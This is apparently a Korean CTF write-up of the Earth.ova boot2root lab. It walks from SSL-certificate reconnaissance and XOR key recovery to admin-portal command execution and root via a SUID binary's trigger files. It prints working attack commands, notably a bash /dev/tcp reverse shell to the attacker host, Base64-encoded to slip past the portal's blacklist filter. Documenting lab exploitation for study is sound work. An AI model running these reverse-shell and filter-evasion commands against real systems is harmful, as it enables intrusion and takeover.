# 03-CTF — Earth.ova (Boot2Root)

> 작성자: 변준혁 · 실습 분류: CTF / 모의침투 · 대상: **Earth.ova** (TryHackMe 계열 Boot2Root 머신)
> 최종 결과: **root 권한 획득 + user/root 플래그 2개 확보**

웹 정보 노출 → 취약한 자체 XOR 암호 → 관리자 포털 원격 명령 실행(RCE) → 입력 필터 우회 리버스 셸 → 커스텀 SUID 바이너리 분석으로 이어지는 **단계적 공격 사슬**을 실습한 기록이다. 각 단계는 "무엇을 보고 어떻게 판단했는지"를 함께 정리했다.

---

## 🎯 목표

- 취약 서버 `earth.local` 의 외부 노출 서비스를 정찰하고, 최종적으로 **시스템 최고 권한(root)** 을 획득한다.
- 침투 경로상의 두 플래그(**user flag**, **root flag**)를 확보한다.

---

## 🧩 환경 (장비 / VM / 네트워크 / IP)

| 구분 | 내용 |
|------|------|
| 가상화 | Oracle VirtualBox |
| 공격 머신 | Kali Linux (`kali-Attacker`) — **192.168.16.53** |
| 대상 머신 | Earth.ova (Fedora, Apache) — **192.168.16.90** |
| 가상 호스트 | `earth.local`, `terratest.earth.local` (동일 IP, Apache VirtualHost) |
| 네트워크 | VirtualBox 내부 네트워크 `192.168.16.0/24` |
| 대상 MAC | `08:00:27:29:16:EA` (VirtualBox NIC) |

> ℹ️ 본 문서의 모든 IP(`192.168.16.x`, `127.0.0.1`)는 **사설 실습 대역**이며 공인 IP가 아니다.
> 문서에 등장하는 자격증명(`terra` / `earthclimatechangebad4humans`, root PW `Earth`)과 플래그는
> **학습용 취약 VM(Earth.ova) 자체의 값**으로, 개인 계정 정보가 아니다.

---

## 🧭 공격 요약 (Kill Chain)

| 단계 | 핵심 판단 | 결과 |
|------|-----------|------|
| ① 정찰 | SSL 인증서에서 숨은 도메인 발견, 테스트 서브도메인이 허술할 것으로 판단 | 가상 호스트 2개 확인 |
| ② 열거 | robots.txt가 지목한 파일에 단서가 있을 것 | 암호방식·계정·재료 수집 |
| ③ 암호해독 | **testdata를 키가 아닌 "평문"으로 보는 역발상** | 관리자 비밀번호 복구 |
| ④ 초기침투 | 관리자 포털의 명령 실행(RCE) 기능 악용 | apache 권한 셸 |
| ⑤ 필터우회 | **필터는 "글자"를 검사 → Base64로 숨겨 통과** | 리버스 셸 획득 |
| ⑥ 권한상승 | **정적 분석(strings) 한계 → 동적 분석(ltrace) 전환** | root 획득 |

---

## 🪜 진행 단계

### STEP 1. 정찰 — 호스트 식별 & 포트 스캔

```bash
sudo netdiscover -r 192.168.16.0
sudo nmap -A -p- 192.168.16.90
```

<details>
<summary>nmap 주요 결과 펼치기</summary>

```
22/tcp  open  ssh      OpenSSH 8.6 (protocol 2.0)
80/tcp  open  http     Apache httpd 2.4.51 ((Fedora) OpenSSL/1.1.1l mod_wsgi/4.7.1 Python/3.9)
|_http-title: Bad Request (400)
443/tcp open  ssl/http Apache httpd 2.4.51 ((Fedora) ...)
| ssl-cert: Subject: commonName=earth.local/stateOrProvinceName=Space
| Subject Alternative Name: DNS:earth.local, DNS:terratest.earth.local
MAC Address: 08:00:27:29:16:EA (Oracle VirtualBox virtual NIC)
```
</details>

- **판단**: 80 포트가 `400 Bad Request` 반환 → 서버가 특정 `Host` 헤더(도메인명)를 기대한다는 신호. 443 SSL 인증서에서 숨은 도메인 2개(`earth.local`, `terratest.earth.local`)를 발견. 이름에 `test`가 붙은 `terratest`가 허술할 것으로 보고 우선 조사.

```bash
# 발견한 도메인을 /etc/hosts 에 등록 (DNS 없이 이름→IP 매핑)
sudo sh -c 'echo "192.168.16.90 earth.local terratest.earth.local" >> /etc/hosts'
```

### STEP 2. 열거 — 웹 단서 수집

```bash
curl -k https://terratest.earth.local/robots.txt        # → Disallow: /testingnotes.*
curl -k https://terratest.earth.local/testingnotes.txt
curl -k https://terratest.earth.local/testdata.txt
```

`testingnotes.txt` 에서 핵심 단서 3가지 확보:

| 단서 | 의미 |
|------|------|
| `Using XOR encryption` | 암호 방식 = XOR |
| `testdata.txt was used to test encryption` | 암호화에 쓰인 재료 파일 |
| `terra used as username` | 관리자 계정명 = `terra` |

```bash
# 본 사이트에서 관리자 경로 디렉터리 열거
gobuster dir -u https://earth.local/ -w /usr/share/wordlists/dirb/common.txt -k -x txt,html
# → admin  (Status: 301) [--> /admin/]
```

### STEP 3. 암호 해독 — 관리자 비밀번호 복구 (CyberChef)

`earth.local` 본 사이트의 "Previous Messages"에서 hex 암호문 3개를 확보해 XOR 복호화.
→ 자료: [`configs/xor_ciphertexts.txt`](configs/xor_ciphertexts.txt), [`configs/testdata_key.txt`](configs/testdata_key.txt)

```
CyberChef Recipe:  From Hex  →  XOR (Key: testdata.txt 내용, UTF-8)
세 번째 메시지 Output:  earthclimatechangebad4humans (무한 반복)
```

- **핵심 역발상**: 처음엔 `testdata.txt`를 **키**로 보고 복호화했으나, 세 번째 메시지에서만 특정 문자열이 **반복**되어 나옴. 관계가 거꾸로였다 — `testdata`는 키가 아니라 **평문**이고, 세 번째 메시지는 그 평문을 실제 키로 암호화한 테스트 결과물. XOR 성질(`암호문 ⊕ 평문 = 키`)에 따라 이 연산이 곧 **키 복구**가 되었다.
- **복구된 자격증명**: `terra` / `earthclimatechangebad4humans`

![CyberChef XOR 키 복구 성공 - earthclimatechangebad4humans 반복 출력](images/00_cyberchef_xor_success.jpg)

(자세한 레시피는 [`scripts/03_crypto.md`](scripts/03_crypto.md) 참고)

### STEP 4. 초기 침투 — 관리자 포털 RCE

`https://earth.local/admin/` 에 `terra` / `earthclimatechangebad4humans` 로 로그인 →
"Admin Command Tool"에서 명령 실행. 현재 권한은 `apache`.

```
whoami  → apache
id      → uid=48(apache) gid=48(apache) groups=48(apache)
find / -perm -4000 -type f 2>/dev/null   → ... /usr/bin/reset_root (커스텀 SUID, 의심)
```

![관리자 포털 RCE - whoami=apache](images/01_admin_rce_whoami.jpg)

- **판단**: RCE는 확인했으나 권한이 웹서버 계정 `apache`. user flag가 있는 `/home/earth`(권한 700)에 접근하려면 권한 상승이 필요. 또 웹 명령창은 대화형 명령(`su`)이 안 돼, 작업 자유도를 위해 리버스 셸이 필요하다고 판단.

### STEP 5. 리버스 셸 — 입력 필터 우회 (Base64)

날것 리버스 셸 명령은 차단됨:

```
CLI> bash -c 'bash -i >& /dev/tcp/192.168.16.53/4444 0>&1'
     → Remote connections are forbidden.
```

![Remote connections forbidden - 입력 필터](images/02_forbidden_filter.jpg)

- **판단**: `/dev/tcp` 등 리버스 셸 특유의 **문자열 패턴**을 검사하는 블랙리스트 필터. 필터는 "의미"가 아니라 "글자"를 보므로, 위험 명령을 Base64로 숨기면 검사 시점엔 탐지되지 않고 서버 내부에서 디코딩되어 실행될 땐 이미 필터를 지난 뒤라 차단되지 않는다.

```bash
# 칼리: 리스너 대기
sudo nc -lvnp 5555

# 관리자 명령창: Base64로 숨긴 리버스 셸 (서버 내부에서 디코딩→실행)
echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjE2LjUzLzU1NTUgMD4mMQ== | base64 -d | bash
# → connect to [192.168.16.53] from [192.168.16.90]  → bash-5.1$ (apache 셸)

# 셸 안정화
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

![리버스 셸 명령의 Base64 인코딩](images/03_base64_revshell_encode.jpg)

> 자료: [`configs/revshell_payload.txt`](configs/revshell_payload.txt)

### STEP 6. 권한 상승 — SUID `reset_root` 분석

```
/usr/bin/reset_root
 → RESET FAILED, ALL TRIGGERS ARE NOT PRESENT.   # 트리거 파일이 있어야 동작
strings /usr/bin/reset_root
 → RESETTING ROOT PASSWORD TO: Earth             # 트리거 충족 시 root PW를 'Earth'로 초기화
```

- **난관과 전환**: 트리거 **파일명**이 `magic_cipher`로 인코딩돼 있어 `strings`로는 실제 경로가 안 보임(평문 추측 실패). → "프로그램이 실제로 어떤 경로를 검사하는지(`access()`)를 직접 봐야 한다"고 판단해 **동적 분석(ltrace)** 으로 전환. 서버엔 분석 도구가 없어 바이너리를 **Base64로 칼리에 반출**해 추적.

```bash
# 대상 서버: Base64로 바이너리 반출
base64 -w0 /usr/bin/reset_root

# 칼리: 복원 후 ltrace 로 access() 추적
base64 -d reset_root.b64 > reset_root ; chmod +x reset_root
ltrace ./reset_root 2>&1 | grep access
#  access("/dev/shm/kHgTFI5G", 0) = -1
#  access("/dev/shm/Zw7bV9U5", 0) = -1
#  access("/tmp/kcM0Wewe", 0)     = -1
```

![reset_root 반출 및 ltrace 준비](images/04_reset_root_prep.jpg)
![ltrace 로 실제 트리거 경로 확인](images/05_ltrace_triggers.jpg)

- **핵심 발견**: 트리거 이름은 `kHgTFI5G` 같은 **추측 불가능한 난수 문자열**(정적 분석으로 못 뚫은 이유). 세 경로 모두 apache가 쓰기 가능한 디렉터리(`/dev/shm`, `/tmp`).

```bash
# 대상 서버(리버스 셸)로 돌아가 트리거 생성 → root 전환
touch /dev/shm/kHgTFI5G /dev/shm/Zw7bV9U5 /tmp/kcM0Wewe
/usr/bin/reset_root
# → RESETTING ROOT PASSWORD TO: Earth
su root        # 비밀번호: Earth
id             # → uid=0(root) gid=0(root) groups=0(root)
```

> 자료: [`configs/reset_root_triggers.txt`](configs/reset_root_triggers.txt)

### STEP 7. 플래그 획득

```bash
cat /root/root_flag.txt              # root 홈에서 발견
ls -la /home/earth                   # user flag 없음 → 다른 경로 탐색
ls /var/earth_web                    # user_flag.txt 발견 (웹 앱 디렉터리)
cat /var/earth_web/user_flag.txt
```

![root flag + uid=0 확인](images/06_root_flag.jpg)
![user flag - /home/earth 아닌 /var/earth_web 에서 발견](images/07_user_flag.jpg)

---

## 🏁 결과

| 플래그 | 위치 | 값 |
|--------|------|-----|
| user flag | `/var/earth_web/user_flag.txt` | `user_flag_3353b67d6437f07ba7d34afd7d2fc27d` |
| root flag | `/root/root_flag.txt` | `root_flag_b0da9554d29db2117b02aa8b66ec492e` |

> apache 권한으로는 `/home/earth`(700)·`/root` 모두 접근 불가였으므로, 두 플래그 모두 **root 권한 획득 후** 열람했다.
> 상세 풀이 보고서: [`reports/Earth_CTF_풀이보고서.pdf`](reports/Earth_CTF_풀이보고서.pdf)

---

## 🛠️ 트러블슈팅

| 증상 | 원인 | 해결 |
|------|------|------|
| IP로 접속 시 `400 Bad Request` | Apache VirtualHost — 올바른 `Host` 헤더 필요 | 인증서의 도메인을 `/etc/hosts`에 등록 후 도메인으로 접속 |
| XOR 복호화가 계속 깨짐 | `testdata`를 키로 오해 (실제로는 평문) | 세 암호문을 각각 복호화 → 키가 반복되는 메시지 포착, 역산으로 키 복구 |
| 리버스 셸 `Remote connections are forbidden` | 웹앱의 문자열 블랙리스트 필터 | 리버스 셸 명령을 Base64로 인코딩해 우회 (서버 내부에서 디코딩 실행) |
| `reset_root` 트리거 파일명 추측 실패 | 파일명이 `magic_cipher`로 인코딩됨, 서버에 `strace/ltrace/gdb` 없음 | 바이너리를 칼리로 반출 → `ltrace`로 `access()` 경로 직접 확인 |
| `su` 비밀번호 입력 불가 | 리버스 셸이 비대화형(no job control) | `python3 -c 'import pty;pty.spawn("/bin/bash")'` 로 셸 안정화 |

---

## 📁 폴더 구조

```
03-ctf/
├── README.md                     # 이 문서
├── configs/                      # 실습에 사용한 자료 파일
│   ├── xor_ciphertexts.txt       #   Previous Messages (XOR 암호문 3개)
│   ├── testdata_key.txt          #   XOR 복호화 평문/키 재료
│   ├── revshell_payload.txt      #   Base64 리버스 셸 페이로드
│   └── reset_root_triggers.txt   #   reset_root 트리거 경로
├── scripts/                      # 단계별 실행 명령 (출력은 주석)
│   ├── 01_recon.sh
│   ├── 02_enum.sh
│   ├── 03_crypto.md              #   CyberChef(GUI) 레시피
│   ├── 04_initial_access.sh
│   └── 05_privesc.sh
├── images/                       # 검증 캡처 (00~07)
└── reports/
    └── Earth_CTF_풀이보고서.pdf    # 풀이 보고서 (3p)
```

---

## 🔒 보안 관점 — 발견된 취약점 (요약)

1. SSL 인증서·robots.txt를 통한 정보 노출(내부 도메인·숨은 파일명)
2. 운영 환경에 테스트 자료(`testingnotes.txt`, `testdata.txt`) 방치
3. 검증되지 않은 자체 구현 XOR 암호(키 재사용·평문 노출)
4. 관리자 포털의 원격 명령 실행(RCE)
5. 블랙리스트 기반 불완전한 입력 필터(Base64로 우회 가능)
6. 위험한 커스텀 SUID 바이너리(`reset_root`)와 공용 경로(`/tmp`, `/dev/shm`) 트리거
